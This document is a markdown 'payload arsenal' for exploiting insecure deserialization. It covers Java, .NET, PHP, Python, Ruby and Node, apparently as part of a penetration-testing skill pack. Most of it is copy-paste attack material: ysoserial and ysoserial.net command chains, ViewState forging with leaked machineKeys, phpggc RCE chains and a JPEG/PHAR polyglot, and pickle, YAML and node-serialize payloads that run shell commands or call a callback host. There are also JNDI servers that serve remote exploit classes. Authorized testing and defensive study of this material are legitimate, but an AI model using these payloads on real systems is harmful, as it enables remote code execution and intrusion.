# Deserialization Payload Arsenal — `godmode-deserialization`

Exhaustive, copy-paste set per language/stack. Authorized testing only. **Always confirm with an OAST/DNS-only probe before firing a command chain**, and treat the first command as the finding — no destructive, persistence, or lateral-movement commands "to prove it." `<id>.oast.site` = your collaborator; `<you>` = your host. Chain availability is version-sensitive: enumerate (GadgetProbe) before you guess. `SKILL.md` carries the curated subset and methodology — this file is the long tail.

---

## 1. Fingerprint the blob (leading bytes / shape)

```text
Java raw          AC ED 00 05              Java base64   rO0AB...
Java gzip+b64     H4sIA...                 .NET BinFmt   AAEAAAD/////  (b64 AAEAAAD/////AQAAAA)
.NET ViewState    __VIEWSTATE=/wE...       .NET Json.NET {"$type":"System...","$values":[...]}
                  (/wE = FF 01 header of an UNENCRYPTED ViewState; a MAC may still be appended; encrypted = no /wE)
React RSC Flight  POST + next-action / rsc-action-id header, body with "$@" / "$1:" references (CVE-2025-55182)
PHP serialize     O:4:"User":2:{...}  a:2:{...}  s:5:"admin";
PHP phar          stub ... ends "GBMB"     Python pickle \x80\x04... (b64 gASV / gAN / gAR)
Ruby Marshal      \x04\x08... (b64 BAh...) Node node-serialize {"x":"_$$ND_FUNC$$_function(){...}()"}
YAML any-lang     !!python/object  !ruby/object  !!com.example...  (tag = instantiation)
                  (Java: SnakeYAML >= 2.0 blocks global tags by default, so !!com.example works only on < 2.0
                   or where the app re-enables them)
```
Look in: cookies/session, `__VIEWSTATE`/`__EVENTVALIDATION`, hidden fields, `Authorization`/custom/`X-*` headers, API JSON with `$type`/`@type`/`rce`, RMI/JMX/T3/IIOP ports, JMS/AMQP brokers, and any import/restore/cache/model-load feature.

---

## 2. Safe OAST-only probes (no command execution)

```bash
# Java — URLDNS: pure DNS lookup, library-independent, proves readObject reached
java -jar ysoserial.jar URLDNS "http://<id>.oast.site" | base64 -w0
# Java — JRMPClient to detect outbound-to-you reachability for JNDI chains
java -jar ysoserial.jar JRMPClient "<you>:1099" | base64 -w0
# Burp GadgetProbe — brute-forces classpath classnames via URLDNS-style callbacks (enumerate libs)
```
```python
# Python — pickle that only does a DNS lookup
import pickle,base64,socket
class P:
    def __reduce__(self): return (socket.gethostbyname,("<id>.oast.site",))
print(base64.b64encode(pickle.dumps(P())).decode())
```
A callback proves the object graph ran; only then escalate to a code-exec chain.

---

## 3. Java — ysoserial chain-selection matrix

```bash
# pick by what's on the classpath (GadgetProbe first)
CommonsCollections5/6     commons-collections 3.1–3.2.1 (CC6 avoids RuntimeExec filter reliance)
CommonsCollections2/4     commons-collections4 4.0
CommonsBeanutils1         commons-beanutils  (⚠ default-broken on Java 16+ module restrictions)
Groovy1                   groovy < 2.4.4
Hibernate1/2              hibernate + a provider
Spring1/2                 spring-core/beans
ROME                      rome RSS lib
Jdk7u21                   pure JDK, no 3rd-party lib (<= 7u21)
C3P0 / Clojure / Vaadin1 / MozillaRhino1/2 / JBossInterceptors1 / JSON1
```
```bash
# generate + transport-encode
java -jar ysoserial.jar CommonsCollections6 'nslookup <id>.oast.site' | base64 -w0   # cookie/field
java -jar ysoserial.jar CommonsCollections6 'id' | gzip | base64 -w0                 # gunzip sinks
java -jar ysoserial.jar CommonsCollections6 'id' | xxd -p | tr -d '\n'               # hex
# Java 17+: many chains die on module/reflection limits — favour chains that reach a still-open
# Runtime.exec/template sink; see OWASP Stuttgart 2024. Automated mining (FLASH, USENIX'25) finds new ones.
```

### JNDI / LDAP / RMI sinks (Log4Shell-class, fastjson `JdbcRowSetImpl`, JNDI lookups)

```bash
# marshalsec: REMOTE-codebase reference (target fetches Exploit.class from http://<you>:8000/) — only
# works while trustURLCodebase is true. README syntax: (LDAP|RMI)RefServer <codebase>#<class> [<port>]
java -cp marshalsec-<ver>-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://<you>:8000/#Exploit" 1389
# then inject a payload whose lookup() points at ldap://<you>:1389/Exploit
# rogue-jndi: LOCAL-factory references for hardened JDKs (Tomcat BeanFactory+ELProcessor, Groovy, WebSphere)
java -jar RogueJndi-1.1.jar --command "nslookup <id>.oast.site" --hostname "<you>"   # then ldap://<you>:1389/o=tomcat
# Prefer local-classpath gadgets (Tomcat BeanFactory/ELProcessor, Groovy, C3P0) over remote codebase,
# which recent JDKs block by default (com.sun.jndi.*.object.trustURLCodebase=false).
```

---

## 4. .NET — formatter × gadget grid (ysoserial.net)

```bash
# BinaryFormatter / LosFormatter / SoapFormatter / NetDataContractSerializer
# (the README's gadget list names LosFormatter for ViewState-style sinks; ObjectStateFormatter appears only
#  for a few gadgets such as ObjRef — use -f LosFormatter, which wraps ObjectStateFormatter)
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate        -c "nslookup <id>.oast.site" -o base64
ysoserial.exe -f LosFormatter    -g TextFormattingRunProperties -c "cmd /c whoami"            -o base64
ysoserial.exe -f LosFormatter    -g TypeConfuseDelegate        -c "nslookup <id>.oast.site" -o base64
# Json.NET with TypeNameHandling != None (Friday-the-13th JSON Attacks)
ysoserial.exe -f Json.Net        -g ObjectDataProvider          -c "nslookup <id>.oast.site" -o raw
# other gadgets: WindowsIdentity, PSObject, DataSet, RolePrincipal, ClaimsIdentity, ActivitySurrogate*
```

### ViewState RCE (requires the machineKey)

Step one is a known-key check, not a gadget. Microsoft (2025-02-06) counted 3,000+ publicly disclosed machine keys:
```bash
badsecrets <viewstate> <generator> https://target.example/page.aspx   # URL needed for .NET 4.5 / IsolateApps derivation
badsecrets --url https://target.example/page.aspx
```
Only with a key match and RoE approval, forge a DNS-only payload:
```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "nslookup <id>.oast.site" \
  --generator=<__VIEWSTATEGENERATOR> \
  --validationkey=<hex> --validationalg=SHA1 \
  --decryptionkey=<hex> --decryptionalg=AES
# Harvest keys from: web.config disclosure/LFI, a dropped "key-leaker" ASPX (ToolShell pattern),
# or known sample/default machineKeys (Sitecore CVE-2025-53690). Then POST as __VIEWSTATE.
# No __VIEWSTATEGENERATOR? add --path=/app/page.aspx --apppath=/app ; .NET 4.0 legacy algorithm: --islegacy
```
SharePoint ToolShell (CVE-2025-53770/53771): auth-bypass to `ToolPane.aspx` → drop ASPX that prints the machineKey → forge a ViewState payload with ysoserial.net.

---

## 5. PHP — POP chains, phpggc, phar://

```bash
phpggc -l                                    # list all chains
phpggc Laravel/RCE9 system id                # object injection into unserialize()
phpggc Symfony/RCE4 system id
phpggc Monolog/RCE1 system 'id' -b           # base64 output
phpggc WordPress/RCE1 ... / Drupal/... / Guzzle/... / ThinkPHP/... / Yii2/...
# fast-path "function/parameter" generic POP when a __destruct/__wakeup reaches call_user_func
```
### phar:// (no `unserialize()` call needed — PHP <= 7.x only)
On PHP 7.x and earlier, Phar metadata is deserialized by any filesystem function touching a `phar://` path (`file_exists`, `fopen`, `getimagesize`, `md5_file`, `is_file`, `stat`, `file`, `copy`). **PHP 8.0+ no longer unserializes Phar metadata automatically** (PHP 8.0 UPGRADING, RFC phar_stop_autoloading_metadata); there a sink needs an explicit `Phar::getMetadata()` / `PharFileInfo::getMetadata()` call on the attacker's archive.
```bash
phpggc -p phar -o evil.phar Monolog/RCE1 system id                    # plain PHAR (also -p tar / -p zip)
phpggc -pj /path/to/real.jpg -o evil.jpg -f Monolog/RCE1 system id    # JPEG/PHAR polyglot; -f = fast destruct
phpggc Monolog/RCE1 --test-payload                                    # check the chain against a local vendor dir
# upload as evil.jpg, then trigger e.g. getimagesize("phar://.../evil.jpg") via a thumbnail/preview feature
```

## 6. Python — pickle / PyYAML / jsonpickle / ML models

```python
# pickle (any pickle.loads/load on untrusted input == RCE)
import pickle,base64,os
class E:
    def __reduce__(self): return (os.system,("curl http://<id>.oast.site",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
```yaml
# PyYAML yaml.load() without SafeLoader
!!python/object/apply:os.system ["nslookup <id>.oast.site"]
!!python/object/apply:subprocess.check_output [["id"]]
!!python/object/new:type [x, !!python/tuple [], {...}]     # richer object graphs
```
```text
# also: jsonpickle.decode, dill, joblib, numpy.load(allow_pickle=True)
# ML model files execute on load(): .pkl .pt(.bin) .h5 .joblib .ckpt -> treat any untrusted model load as RCE
# triage model files with: picklescan <file>  /  fickling --check <file>
```

## 7. Ruby — Marshal / YAML

```text
# Use the maintained public Ruby UNIVERSAL deserialization gadget matched to the target's Ruby/gem
# version (the class graph changes between releases — don't copy a stale one). Confirm with a DNS
# callback before a command payload. Sinks: Marshal.load, YAML.load/Psych.load (pre-3.1 unsafe),
# Oj.load in :object mode. Payload is a Marshal or YAML blob.
```

## 8. Node.js

```javascript
// node-serialize / funcster — IIFE in a function property runs on unserialize()
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('nslookup <id>.oast.site')}()"}
// serialize-javascript / cryo / other eval-y deserializers: look for a function-reviving path
```
See `godmode-prototype-pollution` for JS-native gadget reach without a classic serializer.

## 9. Transport encoding quick-ref

```text
cookie/hidden field : base64         compressed sink : gzip | base64
URL param           : URL-encode (sometimes double)   header : raw or base64, often gzip first
JSON body           : embed as string; escape as needed             socket/RMI : raw bytes
```

## 10. Tooling

```text
ysoserial (Java) https://github.com/frohoff/ysoserial   |  ysoserial.net  |  phpggc  |  marshalsec
Burp: GadgetProbe (classpath enum), Java Deserialization Scanner, Freddy (deser/injection scanner)
Python: picklescan, fickling   |  .NET: ViewState tooling in ysoserial.net (-p ViewState)
```
